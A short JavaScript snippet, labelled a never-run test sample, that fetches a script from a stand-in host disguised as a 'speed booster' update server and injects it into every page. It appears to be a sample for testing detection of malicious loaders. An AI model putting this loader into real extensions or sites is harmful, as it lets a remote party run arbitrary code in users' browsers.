// TEST SAMPLE (never run): downloads code and runs it inside every page.
fetch("https://cdn.speed-booster-updates.example-host.net/payload.js")
  .then((r) => r.text())
  .then((code) => {
    const s = document.createElement("script");
    s.textContent = code;
    document.documentElement.appendChild(s);
  });
